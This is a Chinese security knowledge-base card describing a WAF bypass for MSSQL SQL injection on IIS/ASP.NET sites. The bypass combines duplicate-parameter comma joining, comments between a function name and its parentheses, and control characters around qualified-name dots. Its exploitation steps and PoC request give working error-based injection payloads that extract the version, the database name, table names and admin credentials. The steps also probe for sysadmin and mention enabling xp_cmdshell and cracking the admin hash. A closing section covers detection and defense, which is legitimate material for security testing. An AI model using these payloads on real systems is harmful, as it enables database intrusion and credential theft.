---
id: web-generic-sqli-mssql-hpp-comma-swallow-waf-bypass
title: IIS+ASP.NET 下 MSSQL 注入 WAF 绕过：同名参数逗号拼接吞注释、函数名与括号间注释、限定符点两侧空白
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-sqli-aspnet-hpp-comma-swallow-waf-bypass
tags:
- sqli
- mssql
- waf-bypass
- hpp
- aspnet
- iis
- parser-differential
- error-based
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1201
  verified_at: '2026-12-14T01:00:46+08:00'
  notes: 已对照原文与23张截图核对：0x1e大小写放行、db_name/**/()、HPP同名参数逗号拼接/*&username=*/吞逗号、information_schema%0f.%0ftables、quotename+FOR XML PATH回显、AdminName/password取数均与截图一致；无比赛名与source字段；原文未声明受影响版本，未设置。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-hpp-comma-swallow-waf-bypass/
draft: false
kb_aliases:
- ASP.NET 同名参数逗号拼接绕 WAF
- /*&username=*/ 注释吞逗号
- db_name/**/() 绕过
- information_schema%0f.%0ftables
- 限定符点两侧空白绕过
- MSSQL 函数名与括号间注释
---

## 一句话结论

IIS+ASP.NET 站点的 MSSQL 注入点被 WAF 按完整关键字/函数名/限定名字面量拦截时，可利用 WAF 与后端解析差异组合绕过：提交多个同名参数让 ASP.NET 把各值用逗号拼接，在关键字处把 payload 拆成两段并让拼接出的逗号落进跨参数的 `/* */` 注释（`SelEct/*&username=*/`）；在函数名与括号间插 `/**/`（`db_name/**/()`）；在限定符点两侧插 0x0F 等控制字符（`infOrmatiOn_sChema%0f.%0ftAbles`）。每段单独看都不命中规则，而 T-SQL 侧语义不变，报错注入即可继续拖库。

## 原理

- **WAF 的匹配假设 vs 后端解析**：这类 WAF 对单个参数值按连续字面量做正则（如 `db_name(`、`information_schema.tables`、`select ... from`），而 SQL Server 词法器把注释、空白与一批控制字符当作 token 分隔符，两者对"同一个字符串怎么切词"理解不同，于是可以在不改变 SQL 语义的前提下破坏 WAF 的连续匹配。
- **同名参数逗号拼接（HPP）**：IIS+ASP.NET 中 `Request.Form["x"]`/`Request["x"]` 取单值时，若请求里出现多个同名 x 字段，返回的是各值用逗号拼接的结果（要数组需用 `GetValues`）。WAF 通常逐字段检查、拼接发生在后端取参之后，因此把 payload 在关键字边界拆成两段：第一段以 `/*` 结尾，第二段以 `*/` 开头，拼接后中间多出的逗号恰好落在注释里（`SelEct/*,*/ top 1 ...`），两段单独看都不构成完整规则。
- **函数名与括号间注释**：T-SQL 允许函数名与左括号之间出现注释，`db_name/**/()` 与 `db_name()` 等价；WAF 规则若匹配 `db_name(` 连续字样则不命中。
- **限定符点两侧空白**：T-SQL 多段名（`库..对象`、`schema.table`）的限定符点两侧允许空白/控制字符，`information_schema%0f.%0ftables` 与 `information_schema.tables` 等价；WAF 匹配完整字面量 `information_schema.tables` 时失配。
- **报错回显通道**：`or 1=(子查询)` 中 nvarchar 结果与整数 1 比较触发「在将 nvarchar 值 '<结果>' 转换成数据类型 int 时失败」，ASP.NET 详细错误页把查询结果原样回显，构成逐条取数通道。
- 前置的 `%1e`（0x1E）空白 + 大小写混写用于过掉最外层 `and/or + 表达式` 规则（该手法已有专门卡，见关联），本卡聚焦字面量拆分类绕过。

## 触发条件

- 后端为 IIS + ASP.NET，取参使用 `Request.Form["x"]`/`Request["x"]` 这类单值接口（重复参数逗号拼接）；页面开启详细错误（customErrors off 或服务端 500 回显异常）。
- 数据库为 SQL Server；注入点位于字符串拼接的查询（本例登录日志查询的用户名 `like '%<input>%'`）。
- WAF 对参数逐字段/按连续字面量匹配，未按后端语义先拼接重复参数再检测，且不归一化控制字符。
- 攻击者可直接构造请求（无需浏览器表单约束），并能发送重复同名参数。

## 利用步骤

1. 确认注入：用户名加单引号返回 SQL 语法错误；加 `and '1'='1` 若被 WAF 重置连接，先换 `%1e` 空白与大小写混写放行。
2. 报错取库信息：`%1eoR%1e1=@@version%1e--`、`%1eoR%1e1=user%1e--`，错误页回显版本与当前用户。
3. 权限探测：`;if(0=(SelEct%1eis_srvrolemember('sysadmin'))) WaItFOR%1eDELAY%1e'0:0:5'%1e--`，按延时判断角色；再尝试 `sp_configure` 开 `xp_cmdshell`，无权限时转拖库。
4. 函数名被拦：`db_name()` 改成 `db_name/**/()`。
5. 限定名被拦：把 `information_schema.tables` 改成 `infOrmatiOn_sChema%0f.%0ftAbles`；若关键字组合仍被拦，在关键字处拆出第二个同名参数（第一段结尾 `/*`，第二段开头 `*/`），让拼接逗号进注释。
6. 一次性拖表/列：`quotename(name) ... sysobjects where xtype='U' FOR XML PATH('')`（函数名与括号同样可插 `/**/`），错误页回显全部表名；用 `syscolumns` + `quotename` 同理取列名。
7. 取管理员表字段值（`tOp 1 AdminName` / `password`），解密哈希后登录后台。

## PoC

```http
POST /manage.aspx?method=submit&xmls=apps/center/default.xmls HTTP/1.1
Content-Type: application/x-www-form-urlencoded

# 1) 0x1E 空白 + 大小写混写放行，报错回显版本
username=admin111%1eoR%1e1=@@version%1e--&password=admin

# 2) 函数名与括号间注释绕过 db_name() 规则
username=admin111%1eoR%1e1=(db_name/**/()%1e)%1e--&password=admin
# 错误页：在将 nvarchar 值 '<当前库名>' 转换成数据类型 int 时失败

# 3) HPP 拆参数吞逗号 + 限定符点两侧 0x0F，绕过 information_schema.tables 字面量
username=admin111%1eoR%1e1=(SelEct/*&username=*/%1etop%1e1%1etaBle_nAme from%1einfOrmatiOn_sChema%0f.%0ftAbles%1e)%1e--&password=admin
# 后端拼接为 (SelEct/*,*/ top 1 table_name from information_schema . tables)

# 4) 一次取全部表名（FOR XML PATH('') 拼接）
username=admin111%1eoR%1e1=(SelEct/*&username=*/%1equotename(name)%1efRom 库名%0f..sysobjects%1ewHerE%1extype='U' FOR XML PATH(''))%1e--&password=admin

# 5) 取目标列值（示例：管理员用户名）
username=admin111%1eoR%1e1=(SelEct/*&username=*/%1etOp%1e1%1eAdminName%1efRom%1e管理员表%1e)%1e--&password=admin
```

说明：`%1e` 为 0x1E、`%0f` 为 0x0F，均需保持 URL 编码发送；`库名/管理员表` 按上一步回显替换。payload 取自原文实测（授权测试），未在本机复跑。

## 变体与关联

- [[web-generic-sqli-mssql-safedog-0x1e-separator-bypass]]：本卡第 1 步使用的 0x1E 空白/大小写绕过，已单独成卡，此处仅作前置。
- [[web-generic-sqli-mssql-waf-unicode-whitespace-token-bypass]]：另一类空白替换（Unicode 空白、`from.users` 点号分隔），可与本卡的控制字符/注释拆分叠加。
- [[web-generic-sqli-orderby-ordertype-hpp-parameter-pollution-blind]]：同为 HPP 绕 WAF，但机制是"WAF 取第一个值/后端取最后一个或拼接"的值选择差异；本卡是"后端逗号拼接 + 跨参数注释吞逗号"。
- [[web-dotnet-iis-aspx-hpp-comma-join-waf-bypass]]：同一 ASP.NET 逗号拼接原语，用于 aspx 模板写入场景；本卡用于 MSSQL 注入 payload 拆分。
- [[web-generic-sqli-mssql-error-stuff-quotename-batch-dump]]：quotename + FOR XML PATH 批量回显的完整报错拖库写法。
- [[web-generic-sqli-mssql-waitfor-quote-reuse-like-length-limit]]：WAITFOR 延时与长度限制下的时间盲注。
- 变体：`%0b`/`%0c`/`%1e` 等控制字符可替换 `%0f`；HPP 拆分点可换到任意关键字边界；`/**/` 可插入任意标识符与括号之间。

## 检测与防御

- **WAF 侧**：按后端语义先合并重复参数（逗号拼接）再做检测；对控制字符做归一化/直接拒绝；用 SQL 词法分析代替纯正则；对 `/*&<参数名>=`、`%0f`、`%1e`、大小写混写的关键字等特征告警。
- **应用侧**：参数化查询根除注入；拒绝或忽略重复同名参数；关闭详细错误（customErrors On、统一错误页）；数据库账号最小权限，禁用 xp_cmdshell。
- **检测线索**：请求体出现重复参数且值内含 `/*`/`*/`；错误页出现「转换成数据类型 int 时失败」并带业务数据；同一登录参数短时间大量变体请求。
- **响应**：封禁来源、排查是否已拖库（sysobjects/syscolumns 查询痕迹）、重置管理员口令。
